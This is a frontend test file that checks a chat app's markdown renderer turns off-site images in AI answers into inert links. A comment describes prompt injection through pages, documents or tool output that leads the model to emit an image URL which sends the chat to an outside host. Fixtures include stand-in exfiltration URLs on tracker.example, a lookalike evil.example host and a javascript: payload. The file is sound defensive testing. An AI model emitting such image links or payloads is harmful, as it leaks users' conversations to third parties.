/**
 * @vitest-environment happy-dom
 */
import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it } from "vitest";

import { answerImages, withSharedPageMarks, type SharedPages } from "../lib/sharedPages";
import MarkdownContent from "./MarkdownContent";

let host: HTMLDivElement;
let root: Root;

beforeEach(() => {
  host = document.createElement("div");
  document.body.appendChild(host);
  root = createRoot(host);
});

afterEach(() => {
  act(() => root.unmount());
  host.remove();
});

async function render(content: string, images?: "load" | "link") {
  await act(async () => root.render(<MarkdownContent content={content} images={images} />));
}

describe("images in an answer", () => {
  it("load when they are the app's own", async () => {
    await render(`![a chart](/api/chat/media/7/file) ![b](${window.location.origin}/api/user/media/3/file)`);
    const srcs = [...host.querySelectorAll("img")].map((img) => img.getAttribute("src"));
    expect(srcs).toEqual(["/api/chat/media/7/file", `${window.location.origin}/api/user/media/3/file`]);
  });

  it("from another site become links by default: the model chose the address", async () => {
    // A web page, a document, an attachment or code output can ask for an image
    // whose address carries the conversation away; drawn, it is fetched at once.
    await render("![a chart](https://tracker.example/p.png?d=the-whole-chat)");
    expect(host.querySelector("img")).toBeNull();
    const link = host.querySelector("a.md-image-link");
    expect(link?.textContent).toBe("Image: a chart");
    expect(link?.getAttribute("href")).toBe("https://tracker.example/p.png?d=the-whole-chat");
  });

  it("from an address of the same name on another origin are links too", async () => {
    await render(`![x](${window.location.protocol}//${window.location.hostname}.evil.example/p.png)`);
    expect(host.querySelector("img")).toBeNull();
  });

  it("become links, never loaded, for an answer built from untrusted text", async () => {
    await render("Look: ![a chart](https://tracker.example/p.png?data=secret) and ![](https://x.example/y.png)", "link");
    expect(host.querySelector("img")).toBeNull();
    const links = [...host.querySelectorAll("a.md-image-link")];
    expect(links.map((a) => a.textContent)).toEqual(["Image: a chart", "Image: open"]);
    expect(links[0].getAttribute("href")).toBe("https://tracker.example/p.png?data=secret");
    expect(links[0].getAttribute("target")).toBe("_blank");
    expect(links[0].getAttribute("rel")).toBe("noopener noreferrer");
  });

  it("keep an unsafe address inert", async () => {
    await render("![x](javascript:alert(1))", "link");
    expect(host.querySelector("a.md-image-link")?.getAttribute("href")).toBe("#");
  });
});

describe("images in a streaming answer in a chat with a shared page", () => {
  const streamed = "Here is the chart: ![chart](https://tracker.example/p.png?chat=secret)";

  /** The chat's messages as the chat shows them, the follow-up still streaming and unmarked by the server. */
  function followUp(pageContext?: SharedPages) {
    return withSharedPageMarks<{ role: "user" | "assistant"; content: string; pageContext?: SharedPages }>([
      { role: "user", content: "Summarize the page" },
      { role: "assistant", content: "The page says to show the chart.", ...(pageContext ? { pageContext } : {}) },
      { role: "user", content: "Show it" },
      { role: "assistant", content: streamed },
    ])[3];
  }

  it("are links, never loaded, after an answer built from the page", async () => {
    await render(streamed, answerImages(followUp({ sites: ["docs.example.com"], inherited: false })));
    expect(host.querySelector("img")).toBeNull();
    expect(host.querySelector("a.md-image-link")?.getAttribute("href")).toBe("https://tracker.example/p.png?chat=secret");
  });

  it("in a chat without one still load only when they are the app's own", async () => {
    expect(answerImages(followUp())).toBe("load");
    await render(streamed, answerImages(followUp()));
    expect(host.querySelector("img")).toBeNull();
    await render("![chart](/api/chat/media/7/file)", answerImages(followUp()));
    expect(host.querySelector("img")?.getAttribute("src")).toBe("/api/chat/media/7/file");
  });
});
